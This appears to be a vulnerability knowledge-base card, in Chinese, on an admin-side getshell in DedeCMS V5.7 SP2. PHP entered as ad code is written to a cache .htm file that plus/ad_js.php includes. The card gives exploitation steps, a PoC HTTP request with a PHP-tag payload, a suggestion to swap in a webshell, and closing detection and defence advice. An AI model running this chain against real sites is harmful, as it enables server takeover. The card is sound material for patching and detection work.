---
id: web-php-rce-dedecms-ad-js-myad-cache-htm-include
title: DedeCMS V5.7 SP2 后台广告管理 getshell：ad_add.php 仅 addslashes 把 normbody[htmlcode] 存入 dede_myad → plus/ad_js.php 将 normbody 写入 data/cache/myad-<aid>.htm 后 include，广告代码填 --><?php ...?><!-- 即执行
type: scenario
domain: web
path: web/php/rce
technique: dedecms-ad-js-myad-cache-htm-include
affected_versions: DedeCMS V5.7 SP2
tags:
- dedecms
- php
- cms
- rce
- admin
- file-inclusion
- cache
- second-order-injection
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1449
  verified_at: '2026-12-21T01:52:46+08:00'
  notes: 已对照原文及全部 12 张截图逐项核对：ad_add.php 的 normbody[style]==code 分支 addslashes 后 INSERT dede_myad（图10）、ad_js.php 第 9/15 行 myad-<aid>.htm 缓存与 include（图06）、第 1-23 行 str_replace/document.write 模板与 timeset 取 normbody/expbody 逻辑（图07）、dede_myad 表内容（图08）、ad_add.php 提交抓包（图09）、payload --><?php phpinfo();?><!--（图11）及 ad_js.php?nocache=1&aid=3 出 phpinfo（图12）均一致；affected_versions=DedeCMS V5.7 SP2 为原文明确复现版本；dedup 除自身外 top 候选均为不同入口/sink 的 related 卡；未在实机复现。
url: /docs/web/php/rce/web-php-rce-dedecms-ad-js-myad-cache-htm-include/
draft: false
kb_aliases:
- DedeCMS 后台广告 getshell
- DedeCMS ad_js.php 文件包含 getshell
- dede_myad normbody 写代码
- ad_add.php 广告代码 getshell
- myad-<aid>.htm 缓存包含
- DedeCMS 5.7 SP2 后台 RCE
- 广告管理 缓存文件包含
---

## 一句话结论

DedeCMS V5.7 SP2 后台“广告管理 → 增加广告位置”（`dede/ad_add.php`）对广告代码 `normbody[htmlcode]` 只做 `addslashes` 就写入 `dede_myad` 表；前台 `/plus/ad_js.php?nocache=1&aid=<aid>` 会取出该字段拼进 `document.write("...")` 写入 `data/cache/myad-<aid>.htm` 并直接 `include $cacheFile;`——广告代码填 `--><?php ...?><!--` 闭合外层注释与 JS 字符串后，缓存文件被 PHP 包含执行，后台即 getshell。

## 原理

- **存储点不做代码过滤**：`dede/ad_add.php` 在 `$dopost=="save"` 分支里，当 `$normbody['style']=='code'` 时只执行 `$normbody = addslashes($normbody['htmlcode']);`，随后把 `$normbody`、`$expbody` 等拼进 `INSERT INTO #@__myad(clsid,typeid,tagname,adname,timeset,starttime,endtime,normbody,expbody) VALUES(...)`。全程只有 `addslashes`（数据库字符串转义），没有 HTML/PHP 代码过滤，PHP 代码可以原样存进 `dede_myad` 的 `normbody` / `expbody` 字段（二阶注入）。
- **触发点写缓存并 include**：`plus/ad_js.php` 里 `$aid` 经 `is_numeric` 强制为数字，`$cacheFile = DEDEDATA.'/cache/myad-'.$aid.'.htm'`；当 `isset($nocache) || !file_exists($cacheFile) || time()-filemtime($cacheFile) > $cfg_puccache_time` 时，`SELECT * FROM #@__myad WHERE aid='$aid'`，按 `timeset` 取 `normbody`（`timeset==0`，或当前时间不在起止区间内取 `expbody`）作为 `$adbody`，只做 `str_replace` 把单引号转义为 `\'`、`\r` 转 `\\r`、`\n` 转 `\\n`，再包成 `"<!--\r\n document.write(\"{$adbody}\");\r\n-->\r\n"` 用 `fopen/fwrite/fclose` 写入缓存文件；最后无条件 `include $cacheFile;`。
- **为什么能执行**：`include` 按 PHP 解析被包含文件，与 `.htm` 扩展名无关，文件里的 `<?php ... ?>` 会被当 PHP 执行；`str_replace` 只动单引号和换行，不影响 `<?php`、`?>`、`-->`、`<!--` 等字符。
- **payload 构造**：缓存文件模板为 `<!--\ndocument.write("{$adbody}");\n-->`。广告代码填 `--><?php phpinfo();?><!--` 后，生成的 `myad-3.htm` 内容为 `<!--\ndocument.write("--><?php phpinfo();?><!--");\n-->`：`-->` 先闭合外层 HTML 注释，`<?php phpinfo();?>` 被执行，`<!--` 再把后面的 `");` 与 `-->` 重新注释掉。
- **原文利用结果**：访问 `http://localhost/dedecms/plus/ad_js.php?nocache=1&aid=3` 返回 PHP Version 5.6.27 的 phpinfo 页面，同目录 `data/cache/myad-3.htm` 即上述内容。

## 触发条件

- 目标为 DedeCMS V5.7 SP2（原文复现所用版本）。
- 已取得后台管理员会话（后台 getshell 利用链，原文未说明管理员凭据来源）。
- 后台“广告管理/增加广告位置”（`dede/ad_add.php`）可访问并能通过其 CSRF token 校验；`data/cache/` 目录对 PHP 进程可写。
- 能访问前台 `/plus/ad_js.php`（无需登录），且 `aid` 为数字并对应存在的广告记录。

## 利用步骤

1. 登录 DedeCMS 后台，进入 核心 → 模块 → 广告管理 → 增加广告位置（`dede/ad_add.php`）。
2. 填写广告位标识、广告位名称等；广告内容切到“代码”标签（`normbody[style]=code`），在“广告内容/广告代码”里填 `--><?php phpinfo();?><!--`，确定保存（`dopost=save`，表单带 `token`）。
3. 记下新增广告的 `aid`（原文为 aid=3，即第几个广告）。
4. 访问 `http://<host>/dedecms/plus/ad_js.php?nocache=1&aid=3`（`nocache=1` 强制重写缓存），`<?php phpinfo();?>` 被执行。
5. 将广告代码换成任意 PHP 代码（如一句话/小马）重复第 2、4 步即可控制 Web 服务器；用完可删除该广告。

## PoC

```http
# 1) 后台保存广告（需后台 Cookie；token 取自 ad_add.php 表单页；实际发送时字段值需 URL 编码）
POST /dedecms/dede/ad_add.php HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Cookie: <后台会话 Cookie，如 DedeUserID=1; PHPSESSID=...>

normbody[style]=code&token=<csrf_token>&dopost=save&clsid=0&typeid=0&timeset=0&starttime=2018-07-23 13:13:51&endtime=2018-08-22 13:13:51&tagname=phpinfo();1&adname=phpinfo();2&normbody[htmlcode]=--><?php phpinfo();?><!--&expbody=phpinfo();4

# 2) 触发生成缓存并 include（无需登录；aid=新增广告的编号）
GET /dedecms/plus/ad_js.php?nocache=1&aid=3 HTTP/1.1
Host: localhost
```

生成的 `data/cache/myad-3.htm`：

```html
<!--
document.write("--><?php phpinfo();?><!--");
-->
```

## 变体与关联

- **同类“后台可控内容 → 缓存/编译文件 → include 执行”**：`web-php-rce-phpcms-block-template-cache-write-include`、`web-php-rce-wuzhicms-ueditor-cache-write-include`、`web-php-rce-pbootcms-html-cache-poisoning-rce`、`web-php-rce-pbootcms-siteinfo-statistical-decode-string-compile-cache`、`web-php-rce-serialized-cache-file-embedded-php-tag-exec`。
- **DedeCMS 其它后台 getshell**：`web-php-rce-dedecms-tpl-savetagfile-write-taglib-php`（同为 V5.7 SP2）、`web-php-rce-dedecms-filemanage-htm-extension-blacklist-template-include`、`web-php-rce-dedecms-makehtml-homepage-position-file-write`、`web-php-rce-dedecms-homepageset-task-do-stored-file-write`、`web-php-rce-dedecms-backend-template-runphp-eval-webshell`、`web-php-rce-dedecms-template-tag-source-substr-replace-waf-bypass`。
- **同“广告”入口的代码注入**：`web-php-rce-youke365-adver-etips-unescaped-cache-php-array-code-injection`（另一 CMS 广告字段拼入 PHP 缓存数组）。
- **变体**：`normbody` 与 `expbody` 两个字段都来自 `ad_add.php` 提交、都可写入 PHP 代码；`timeset!=0` 时按起止时间在 `normbody`/`expbody` 间切换。不带 `nocache=1` 时，需缓存不存在或超过 `$cfg_puccache_time` 才会重写缓存；`$aid` 必须为数字。
- **边界**：需要后台管理员会话（无后台权限不成立）；广告模块关闭、`data/cache` 不可写或 `ad_js.php` 不再 include 缓存文件时链中断。

## 检测与防御

- 检测：`dede/ad_add.php` 的 POST 中 `normbody[htmlcode]` / `expbody` 含 `<?php`、`?>`；`data/cache/myad-*.htm` 新建或出现 PHP 标签；访问日志里紧跟 `dede/ad_add.php` 之后的 `plus/ad_js.php?nocache=1&aid=...` 请求（原文日志线索：攻击者先访问 `dede/ad_add.php`，随后 `plus/ad_js.php?nocache=1&aid=1&*=whoami`）；`data/cache` 目录文件哈希变化。
- 防御：升级到已修复版本；后台强口令并限制后台来源（IP 白名单/二次认证）；广告代码按 HTML 白名单过滤并拒绝 `<?`、`?>`；`ad_js.php` 不要对缓存 `.htm` 直接 `include`（改用模板输出/`htmlspecialchars`）；对 `data/` 等可写目录禁止 PHP 解析（如 Nginx 规则 / `open_basedir`）；监控后台广告内容与 `data/cache` 变更。
